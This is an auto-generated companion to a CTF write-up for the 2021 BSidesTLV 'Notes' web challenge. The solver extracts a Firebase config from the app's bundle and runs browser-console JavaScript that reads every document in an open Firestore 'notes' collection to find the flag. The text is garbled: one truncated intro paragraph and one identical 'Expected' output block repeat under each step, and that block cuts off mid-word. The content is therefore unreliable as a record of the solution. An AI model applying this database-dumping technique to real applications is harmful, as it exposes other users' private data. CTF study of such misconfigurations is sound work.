# Notes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4475C2BEA6FB125B`
> Repository: Dvd848/CTFs
> Original path: 2021_BSidesTLV/Notes.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_BSidesTLV/Notes.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2021 BSidesTLV
**Difficulty:** 

## Description

I made an application that you can store your notes! Browse and feel free to use it for your purpose :)

## Concept

I made an application that you can store your notes! Browse and feel free to use it for your purpose :)

## Objective

Reproduce the documented solution for Notes and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Phases

### exploitation: Solution

We visit the attached website and find a react-based note-keeping application. It has a text box for providing notes, and a submit button. Adding a note will display it in the list of "Items for Update". Let's try to submit a new note and follow the browser Network tab in the Developer Tools to see what happens: We see that the request is being sent to FireBase. It contains the contents of the note we've added ("Test") and our user-id ("c2c8665c-0baf-7158-cb68-61ad8fe2d39b"). It also contains a

Documented artifact:
POST /google.firestore.v1.Firestore/Write/channel?database=projects%2Fnotes-d70f4%2Fdatabases%2F(default)&VER=8&gsessionid=QYHTLdO6w42YgFtBAi54B_fHkTiz0ZSqrg5M5vPdpcI&SID=WscmknaqQYD9YF-oZ1BZUw&RID=93137&AID=1&zx=oyum0qd2x67j&t=1 HTTP/1.1
Host: firestore.googleapis.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:90.0) Gecko/20100101 Firefox/90.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 443
Origin: https://notes.ctf.bsidestlv.com
Alt-Used: firestore.googleapis.com
Connection: keep-alive
Referer: https://notes.ctf.bsidestlv.com/
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: cross-site

count=1
ofs=1
req0___data__={"streamToken":"GRBoQgKB9LW1","writes":[{"update":{"name":"projects/notes-d70f4/databases/(default)/documents/notes/HP265B9ykQyyj15TbAy9","fields":{"message":{"stringValue":"Test"},"uid":{"stringValue":"c2c8665c-0baf-7158-cb68-61ad

**Expected:** (this["webpackJsonpnotes-app"] = this["webpackJsonpnotes-app"] || []).push([
    [0], {
        20: function(e, t, n) {},
        21: function(e, t, n) {},
        25: function(e, t, n) {
            "use strict";
            n.r(t);
            var c = n(6),
                s = n.n(c),
                a = n(14),
                i = n.n(a),
                o = (n(20), n(21), n(15)),
                r = n(12),
                d = (n(22), n(10));
            n(26);
            d.a.initializeApp({
                apiKey: <REDACTED_SECRET>",
                authDomain: "notes-d70f4.firebaseapp.com",
                projectId: "notes-d70f4",
                storageBucket: "notes-d70f4.appspot.com",
                messagingSenderId: "905829683791",
                appId: "1:905829683791:web:2a16df7f50b7075632d03a",
                measurementId: "G-13RYWT5D31"
            });
            var l = d.a,
                u = n(2);

            function j() {
              
...
44FpMEvTNPNKeoglPjHJ => {{ flag }}
63b6NGGQ5jUwv7k3L3m9 => get flagz
8HW3Z6WVlkC0I46YJBJW => flag
flag
BZxcAsFOgx0J6gxxozaN => flag
Gpr2edxdm0LG5dQDmxLC => flag
Hq7yh4ztSiR9tjSRxMoW => flag
Jdypc

### exploitation: Solution (command 2)

We visit the attached website and find a react-based note-keeping application. It has a text box for providing notes, and a submit button. Adding a note will display it in the list of "Items for Update". Let's try to submit a new note and follow the browser Network tab in the Developer Tools to see what happens: We see that the request is being sent to FireBase. It contains the contents of the note we've added ("Test") and our user-id ("c2c8665c-0baf-7158-cb68-61ad8fe2d39b"). It also contains a

```javascript
// Add the FireBase API:

var script = document.createElement('script');
script.type = 'text/javascript';
script.src = "https://www.gstatic.com/firebasejs/8.7.1/firebase-app.js";
document.head.appendChild(script);

var script = document.createElement('script');
script.type = 'text/javascript';
script.src = "https://www.gstatic.com/firebasejs/8.7.1/firebase-firestore.js";
document.head.appendChild(script);

// Initialize Cloud Firestore through Firebase, based on API details we found earlier:
var c = firebase.initializeApp({
            apiKey: <REDACTED_SECRET>",
            authDomain: "notes-d70f4.firebaseapp.com",
            projectId: "notes-d70f4",
            storageBucket: "notes-d70f4.appspot.com",
            messagingSenderId: "905829683791",
            appId: "1:905829683791:web:2a16df7f50b7075632d03a",
            measurementId: "G-13RYWT5D31"
        });
```

**Expected:** (this["webpackJsonpnotes-app"] = this["webpackJsonpnotes-app"] || []).push([
    [0], {
        20: function(e, t, n) {},
        21: function(e, t, n) {},
        25: function(e, t, n) {
            "use strict";
            n.r(t);
            var c = n(6),
                s = n.n(c),
                a = n(14),
                i = n.n(a),
                o = (n(20), n(21), n(15)),
                r = n(12),
                d = (n(22), n(10));
            n(26);
            d.a.initializeApp({
                apiKey: <REDACTED_SECRET>",
                authDomain: "notes-d70f4.firebaseapp.com",
                projectId: "notes-d70f4",
                storageBucket: "notes-d70f4.appspot.com",
                messagingSenderId: "905829683791",
                appId: "1:905829683791:web:2a16df7f50b7075632d03a",
                measurementId: "G-13RYWT5D31"
            });
            var l = d.a,
                u = n(2);

            function j() {
              
...
44FpMEvTNPNKeoglPjHJ => {{ flag }}
63b6NGGQ5jUwv7k3L3m9 => get flagz
8HW3Z6WVlkC0I46YJBJW => flag
flag
BZxcAsFOgx0J6gxxozaN => flag
Gpr2edxdm0LG5dQDmxLC => flag
Hq7yh4ztSiR9tjSRxMoW => flag
Jdypc

### exploitation: Solution (command 3)

We visit the attached website and find a react-based note-keeping application. It has a text box for providing notes, and a submit button. Adding a note will display it in the list of "Items for Update". Let's try to submit a new note and follow the browser Network tab in the Developer Tools to see what happens: We see that the request is being sent to FireBase. It contains the contents of the note we've added ("Test") and our user-id ("c2c8665c-0baf-7158-cb68-61ad8fe2d39b"). It also contains a

```javascript
c.firestore().collection("notes").get().then((querySnapshot) => {
    querySnapshot.forEach((doc) => {
        console.log(doc.id + ' => ' + doc.data().message);
    });
});
```

**Expected:** (this["webpackJsonpnotes-app"] = this["webpackJsonpnotes-app"] || []).push([
    [0], {
        20: function(e, t, n) {},
        21: function(e, t, n) {},
        25: function(e, t, n) {
            "use strict";
            n.r(t);
            var c = n(6),
                s = n.n(c),
                a = n(14),
                i = n.n(a),
                o = (n(20), n(21), n(15)),
                r = n(12),
                d = (n(22), n(10));
            n(26);
            d.a.initializeApp({
                apiKey: <REDACTED_SECRET>",
                authDomain: "notes-d70f4.firebaseapp.com",
                projectId: "notes-d70f4",
                storageBucket: "notes-d70f4.appspot.com",
                messagingSenderId: "905829683791",
                appId: "1:905829683791:web:2a16df7f50b7075632d03a",
                measurementId: "G-13RYWT5D31"
            });
            var l = d.a,
                u = n(2);

            function j() {
              
...
44FpMEvTNPNKeoglPjHJ => {{ flag }}
63b6NGGQ5jUwv7k3L3m9 => get flagz
8HW3Z6WVlkC0I46YJBJW => flag
flag
BZxcAsFOgx0J6gxxozaN => flag
Gpr2edxdm0LG5dQDmxLC => flag
Hq7yh4ztSiR9tjSRxMoW => flag
Jdypc

## Source

- Repository: `Dvd848/CTFs`
- Path: `2021_BSidesTLV/Notes.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_BSidesTLV/Notes.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
